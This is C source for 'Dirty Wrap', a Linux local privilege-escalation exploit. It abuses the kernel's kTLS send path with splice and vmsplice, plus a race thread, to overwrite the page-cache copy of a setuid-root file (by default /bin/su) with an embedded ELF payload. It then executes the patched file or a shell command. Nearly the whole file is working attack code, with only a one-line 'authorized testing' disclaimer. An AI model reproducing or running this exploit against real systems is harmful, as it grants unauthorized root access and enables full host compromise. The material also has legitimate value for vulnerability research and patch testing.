/*
 * SPDX-License-Identifier: MIT
 *
 * Dirty Wrap - C port of DirtyWrap.py.
 *
 * Page-cache overwrite primitive for the Linux kTLS send path. The target is
 * the leading part of any readable setuid-root file, replaced in page cache
 * with a complete freestanding ELF payload embedded at link time. This avoids
 * assumptions about the target's ELF layout or entry point.
 *
 * Usage: DirtyWrap [target] [command]
 *   target   default: /bin/su
 *   command  optional shell command to run after patching; when omitted the
 *            target itself is executed directly.
 *
 * For authorized testing only.
 */

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

#ifndef SOL_TCP
#define SOL_TCP 6
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT 0x40
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define DEFAULT_TARGET "/bin/su"
#define PAGE_SIZE 4096
#define DET_CHUNK_MAX 34
#define RACE_CHUNK_MAX 15

/* Symbols synthesized by `ld -r -b binary -o payload.o payload`. */
extern const unsigned char _binary_payload_start[];
extern const unsigned char _binary_payload_end[];
#define PAYLOAD (_binary_payload_start)
#define PAYLOAD_LEN ((size_t)(_binary_payload_end - _binary_payload_start))

/* TLS 1.2, TLS_CIPHER_AES_GCM_128, all-zero iv/key/salt/seq. */
static const unsigned char tls_crypto_info[40] = {
    0x03, 0x03, 0x33,
};

static const char fill_bytes[16] = "CCCCCCCCCCCCCCCC";

static int g_sock = -1;
static unsigned char g_race_payload[RACE_CHUNK_MAX + 1];
static size_t g_race_payload_len;
static atomic_int g_race_step = 0;

static unsigned char g_gadget_buf[4096];
static unsigned char g_drain_buf[1 << 20];

static void die(const char *what)
{
    fprintf(stderr, "DirtyWrap: %s: %s\n", what, strerror(errno));
    exit(EXIT_FAILURE);
}

static void usage(FILE *stream, const char *prog)
{
    fprintf(stream,
            "usage: %s [target] [command]\n"
            "  target   readable setuid-root file to patch in page cache"
            " (default: " DEFAULT_TARGET ")\n"
            "  command  optional shell command to run after patching;"
            " if omitted, target is exec'd directly\n",
            prog);
}

static int send_all(int fd, const void *buf, size_t len, int flags)
{
    const unsigned char *p = buf;

    while (len > 0) {
        ssize_t n = send(fd, p, len, flags);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0) {
            errno = EPIPE;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static void *race_sender(void *arg)
{
    (void)arg;

    for (;;) {
        int step = atomic_load_explicit(&g_race_step, memory_order_acquire);

        if (step == 1) {
            if (send_all(g_sock, g_race_payload, 1, MSG_MORE) < 0)
                die("race send single byte");
            atomic_store_explicit(&g_race_step, 2, memory_order_release);
        } else if (step == 3) {
            if (send_all(g_sock, g_race_payload, g_race_payload_len,
                         MSG_MORE) < 0)
                die("race send payload");
            atomic_store_explicit(&g_race_step, 4, memory_order_release);
        } else {
            sched_yield();
        }
    }

    return NULL;
}

static int first_wrong_byte(int target, off_t base_off,
                            unsigned char *scratch)
{
    ssize_t got = pread(target, scratch, PAYLOAD_LEN, base_off);

    if (got < 0)
        die("pread target");
    if ((size_t)got != PAYLOAD_LEN) {
        fprintf(stderr, "DirtyWrap: short read from target\n");
        exit(EXIT_FAILURE);
    }

    for (size_t i = 0; i < PAYLOAD_LEN; i++) {
        if (scratch[i] != PAYLOAD[i])
            return (int)i;
    }
    return -1;
}

int main(int argc, char **argv)
{
    const char *target_path = DEFAULT_TARGET;
    const char *command = NULL;
    int target;
    struct stat st;
    unsigned char *scratch;
    int sock;
    int pipefd[2];
    int sp[2];
    struct sockaddr_in addr;
    socklen_t addr_len;
    struct iovec gadget_iov;
    pthread_t thread;
    off_t base_off = 0;
    int deterministic;
    int pos;

    if (argc > 1 && (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help"))) {
        usage(stdout, argv[0]);
        return 0;
    }
    if (argc > 3) {
        usage(stderr, argv[0]);
        return 2;
    }
    if (argc > 1)
        target_path = argv[1];
    if (argc > 2)
        command = argv[2];

    if (PAYLOAD_LEN == 0) {
        fprintf(stderr, "DirtyWrap: embedded payload is empty\n");
        return 1;
    }

    signal(SIGPIPE, SIG_IGN);

    target = open(target_path, O_RDONLY | O_CLOEXEC);
    if (target < 0)
        die("open target");

    if (fstat(target, &st) < 0)
        die("fstat target");
    if (!S_ISREG(st.st_mode)) {
        fprintf(stderr, "DirtyWrap: %s is not a regular file\n", target_path);
        return 1;
    }
    if (st.st_size < (off_t)PAYLOAD_LEN) {
        fprintf(stderr,
                "DirtyWrap: %s is only %lld bytes, smaller than the %zu-byte "
                "payload; DirtyWrap cannot extend a file\n",
                target_path, (long long)st.st_size, PAYLOAD_LEN);
        return 1;
    }
    if (st.st_uid != 0 || !(st.st_mode & S_ISUID)) {
        fprintf(stderr,
                "[!] warning: %s is not setuid-root (uid=%u mode=%04o)\n",
                target_path, (unsigned)st.st_uid,
                (unsigned)(st.st_mode & 07777));
    }

    fprintf(stderr, "[+] target:  %s\n", target_path);
    fprintf(stderr, "[+] payload: %zu bytes\n", PAYLOAD_LEN);
    if (command)
        fprintf(stderr, "[+] command: sh -c '%s'\n", command);

    scratch = malloc(PAYLOAD_LEN);
    if (!scratch)
        die("malloc");

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0)
        die("socket");

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = 0;

    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0)
        die("bind");
    addr_len = sizeof(addr);
    if (getsockname(sock, (struct sockaddr *)&addr, &addr_len) < 0)
        die("getsockname");
    if (connect(sock, (struct sockaddr *)&addr, addr_len) < 0)
        die("connect");

    if (system("aa-exec -p rpm unshare -Urn ip l a x type bond 2>/dev/null"
               " || unshare -Urn ip l a x type bond 2>/dev/null") < 0)
        die("system");

    if (setsockopt(sock, SOL_TCP, TCP_ULP, "tls", 3) < 0)
        die("setsockopt(TCP_ULP)");
    if (setsockopt(sock, SOL_TLS, TLS_TX, tls_crypto_info,
                   sizeof(tls_crypto_info)) < 0)
        die("setsockopt(TLS_TX)");

    if (pipe(pipefd) < 0)
        die("pipe");
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) < 0)
        die("socketpair");

    gadget_iov.iov_base = g_gadget_buf;
    gadget_iov.iov_len = 1;

    g_sock = sock;
    {
        int err = pthread_create(&thread, NULL, race_sender, NULL);
        if (err != 0) {
            errno = err;
            die("pthread_create");
        }
    }
    pthread_detach(thread);

    deterministic = 1;
    pos = first_wrong_byte(target, base_off, scratch);

    while (pos >= 0) {
        size_t n = PAYLOAD_LEN - (size_t)pos;
        size_t page_left =
            PAGE_SIZE - (size_t)((base_off + (off_t)pos) % PAGE_SIZE);

        if (deterministic && n > DET_CHUNK_MAX)
            n = DET_CHUNK_MAX;
        if (n > page_left)
            n = page_left;

        if (deterministic) {
            (void)lseek(target, base_off + (off_t)pos, SEEK_SET);
            (void)splice(target, NULL, pipefd[1], NULL, n, 0);
            (void)splice(pipefd[0], NULL, sock, NULL, n, SPLICE_F_MORE);
            if (send_all(sp[0], fill_bytes, 16, 0) < 0)
                die("send sp[0]");
            (void)splice(sp[1], NULL, pipefd[1], NULL, 16, 0);
            (void)splice(pipefd[0], NULL, sock, NULL, 16, SPLICE_F_MORE);
            if (send_all(sock, PAYLOAD + pos, n, MSG_MORE) < 0)
                die("send payload");
        } else {
            size_t filler;

            if (n > RACE_CHUNK_MAX)
                n = RACE_CHUNK_MAX;
            filler = 16 - n;

            g_race_payload[0] = 0x90;
            memcpy(g_race_payload + 1, PAYLOAD + pos, n);
            g_race_payload_len = n + 1;
            atomic_store_explicit(&g_race_step, 1, memory_order_release);

            while (atomic_load_explicit(&g_race_step,
                                        memory_order_acquire) != 2)
                sched_yield();

            if (send_all(sp[0], fill_bytes, filler, 0) < 0)
                die("send sp[0]");
            (void)lseek(target, base_off + (off_t)pos, SEEK_SET);
            (void)splice(target, NULL, pipefd[1], NULL, n, 0);
            (void)splice(sp[1], NULL, pipefd[1], NULL, filler, 0);
            (void)vmsplice(pipefd[1], &gadget_iov, 1, 0);
            atomic_store_explicit(&g_race_step, 3, memory_order_release);

            (void)splice(pipefd[0], NULL, sock, NULL, n + filler + 1, 0);

            while (atomic_load_explicit(&g_race_step,
                                        memory_order_acquire) != 4)
                sched_yield();
            atomic_store_explicit(&g_race_step, 0, memory_order_release);
        }

        if (send_all(sock, "Z", 1, 0) < 0)
            die("flush record");
        (void)recv(sock, g_drain_buf, sizeof(g_drain_buf), MSG_DONTWAIT);

        int next = first_wrong_byte(target, base_off, scratch);
        if (deterministic && next == pos)
            deterministic = 0;
        pos = next;
    }

    free(scratch);

    if (command) {
        execl("/bin/sh", "sh", "-c", command, (char *)NULL);
        die("execl /bin/sh");
    }

    execl(target_path, target_path, (char *)NULL);
    die("execl target");
}
